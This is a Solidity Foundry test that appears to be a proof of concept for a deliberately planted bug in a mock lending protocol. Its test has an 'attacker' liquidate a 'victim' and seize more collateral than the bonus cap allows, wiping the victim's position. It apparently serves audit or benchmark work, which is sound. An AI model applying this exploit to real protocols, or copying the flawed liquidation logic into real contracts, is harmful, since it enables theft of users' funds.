// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";

import {BaseTest} from "./helpers/BaseTest.sol";
import {IPriceOracle} from "src/interfaces/IPriceOracle.sol";
import {ILendingPool} from "src/interfaces/ILendingPool.sol";
import {Lending} from "src/Lending/Lending.sol";
import {LendingMath} from "src/Lending/LendingMath.sol";
import {PriceOracle} from "src/PriceOracle.sol";
import {MockERC20} from "src/mocks/MockERC20.sol";

contract PlantPoC is BaseTest {
    uint256 internal constant USDC_PRICE = 1e8;
    uint256 internal constant WETH_PRICE = 2_000e8;
    uint256 internal constant WBTC_PRICE = 30_000e8;

    MockERC20 internal usdc;
    MockERC20 internal weth;
    MockERC20 internal wbtc;
    Lending internal lending;
    PriceOracle internal oracle;

    address internal attacker;
    address internal victim;
    address internal wethBorrower;
    address internal liquidityProvider;

    function setUp() public override {
        super.setUp();

        attacker = makeAddr("attacker");
        victim = makeAddr("victim");
        wethBorrower = makeAddr("wethBorrower");
        liquidityProvider = makeAddr("liquidityProvider");

        usdc = deployMockToken("USDC", 6);
        weth = deployMockToken("WETH", 18);
        wbtc = deployMockToken("WBTC", 8);

        vm.startPrank(owner);
        oracle = new PriceOracle();
        lending = new Lending(IPriceOracle(address(oracle)), 5_000);
        _listReserve(address(usdc), 8_000, 8_500, 500, 1_000, true, true);
        _listReserve(address(weth), 7_500, 8_000, 500, 1_000, true, true);
        _listReserve(address(wbtc), 7_000, 7_500, 500, 1_000, true, true);
        oracle.setPrice(address(usdc), USDC_PRICE);
        oracle.setPrice(address(weth), WETH_PRICE);
        oracle.setPrice(address(wbtc), WBTC_PRICE);
        vm.stopPrank();

        _mintAndApprove(usdc, liquidityProvider, 200_000e6);
        _mintAndApprove(weth, liquidityProvider, 1_000 ether);
        _mintAndApprove(wbtc, wethBorrower, 100e8);
        _mintAndApprove(weth, victim, 10 ether);
        _mintAndApprove(usdc, attacker, 20_000e6);
    }

    function testPoC_liquidationScaleProofOverSeizesCollateral() public {
        vm.prank(liquidityProvider);
        lending.supply(address(usdc), 100_000e6, liquidityProvider);

        vm.prank(liquidityProvider);
        lending.supply(address(weth), 1_000 ether, liquidityProvider);

        vm.prank(victim);
        lending.supply(address(weth), 10 ether, victim);

        vm.prank(wethBorrower);
        lending.supply(address(wbtc), 100e8, wethBorrower);

        vm.prank(wethBorrower);
        lending.borrow(address(weth), 900 ether, wethBorrower);

        advanceSeconds(2 * 365 days);
        lending.accrueInterest(address(weth));

        ILendingPool.Reserve memory wethReserve = lending.getReserveData(address(weth));
        assertGt(wethReserve.supplyIndex, lending.RAY(), "setup did not lift supply index");

        vm.startPrank(owner);
        oracle.setPrice(address(usdc), USDC_PRICE);
        oracle.setPrice(address(weth), WETH_PRICE);
        oracle.setPrice(address(wbtc), WBTC_PRICE);
        vm.stopPrank();

        vm.prank(victim);
        lending.borrow(address(usdc), 10_000e6, victim);

        vm.prank(owner);
        oracle.setPrice(address(weth), 500e8);

        (,,, uint256 healthFactor) = lending.getUserAccountData(victim);
        assertLt(healthFactor, lending.MIN_HEALTH_FACTOR(), "victim must be liquidatable");

        uint256 repayAmount = 5_000e6;
        uint256 debtValueWad = LendingMath.assetValueWad(repayAmount, 6, USDC_PRICE);
        uint256 baseCollateral = LendingMath.amountFromValueWad(debtValueWad, 18, 500e8, Math.Rounding.Floor);
        uint256 legalMaxSeize = Math.mulDiv(baseCollateral, 10_500, 10_000, Math.Rounding.Floor);

        uint256 attackerWethBefore = weth.balanceOf(attacker);
        uint256 attackerUsdcBefore = usdc.balanceOf(attacker);

        vm.startPrank(attacker);
        (, uint256 collateralSeized) = lending.liquidate(victim, address(weth), address(usdc), repayAmount);
        lending.withdraw(address(weth), type(uint256).max, attacker);
        vm.stopPrank();

        uint256 attackerWethAfter = weth.balanceOf(attacker);
        uint256 attackerUsdcAfter = usdc.balanceOf(attacker);

        assertGt(collateralSeized, legalMaxSeize, "plant did not exceed liquidation bonus cap");
        assertGt(attackerWethAfter - attackerWethBefore, legalMaxSeize, "attacker did not extract excess WETH");
        assertEq(attackerUsdcBefore - attackerUsdcAfter, repayAmount, "unexpected liquidation cost");

        (uint256 victimCollateralAfter,) = lending.getUserReserveData(victim, address(weth));
        assertEq(victimCollateralAfter, 0, "victim collateral was not wiped");
    }

    function _listReserve(
        address asset,
        uint16 collateralFactorBps,
        uint16 liquidationThresholdBps,
        uint16 liquidationBonusBps,
        uint16 reserveFactorBps,
        bool borrowEnabled,
        bool useAsCollateral
    ) internal {
        lending.listReserve(
            asset,
            ILendingPool.InterestRateParams({
                baseRateRayPerYear: 0,
                slope1RayPerYear: 2e26,
                slope2RayPerYear: 8e26,
                optimalUtilizationBps: 8_000
            }),
            collateralFactorBps,
            liquidationThresholdBps,
            liquidationBonusBps,
            reserveFactorBps,
            borrowEnabled,
            useAsCollateral
        );
    }

    function _mintAndApprove(MockERC20 token, address user, uint256 amount) internal {
        mintAndApprove(token, user, address(lending), amount);
    }
}
